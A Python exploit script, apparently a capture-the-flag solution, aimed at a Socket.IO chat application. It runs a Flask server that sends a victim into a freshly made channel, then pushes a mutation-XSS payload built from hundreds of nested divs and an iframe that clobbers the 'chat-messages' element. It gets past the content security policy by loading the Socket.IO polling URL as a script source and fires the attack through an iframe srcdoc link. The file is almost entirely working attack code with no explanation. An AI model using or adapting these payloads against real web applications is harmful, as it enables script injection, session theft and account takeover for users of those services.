from uuid import uuid4
from flask import Flask, redirect
from urllib.parse import urlencode
from threading import Thread
import requests
import json
import re

app = Flask(__name__)

HOST = "http://localhost:3000"


class SocketIOClient:
    def __init__(self):
        r = requests.get(HOST + "/socket.io/",
                         params={"EIO": "4", "transport": "polling"})
        r.raise_for_status()
        self.sid = json.loads(r.text[1:])["sid"]

    @property
    def url(self):
        params = {"EIO": "4", "transport": "polling", "sid": self.sid}
        return HOST + "/socket.io/?" + urlencode(params)

    def send(self, data):
        r = requests.post(HOST + "/socket.io/",
                          params={"EIO": "4", "transport": "polling", "sid": self.sid}, data=data)
        r.raise_for_status()
        return r.text

    def recv(self):
        r = requests.get(self.url)
        r.raise_for_status()
        code, json_data = re.match(r'(\d+)(.*)', r.text).groups()
        try:
            json_data = json.loads(json_data)
        except json.JSONDecodeError:
            pass
        return int(code), json_data


def send_xss(client: SocketIOClient):
    print(client.recv())  # join message
    print(client.recv())  # updated user list

    # Send Mutation XSS preparation
    payload = f'{"<div>"*510}<table><tr><td><iframe id="chat-messages">'
    client.send('42' + json.dumps(["send_message", payload]))

    # Prepare CSP Bypass
    client_xss = SocketIOClient()
    client_xss.send("40/alert(origin),")

    # Trigger XSS
    payload = f"""<a id="</iframe><iframe srcdoc='<script/src={client_xss.url}></script>'>">"""
    client.send('42' + json.dumps(["send_message", payload]))


@app.route('/')
def index():
    # Create session
    client = SocketIOClient()
    client.send('40')
    print(client.recv())
    # Create channel
    channelId = str(uuid4())
    print(f"{channelId=}")
    # Join channel
    client.send('42' + json.dumps(["join_channel",
                {"channelId": channelId, "username": "hacker"}]))
    print(client.recv())

    # Redirect victim to channel, while we wait for the join message and then send XSS
    t = Thread(target=send_xss, args=(client,))
    t.start()

    return redirect(HOST + f"/chat/{channelId}")


if __name__ == '__main__':
    app.run(host="0.0.0.0", debug=True)
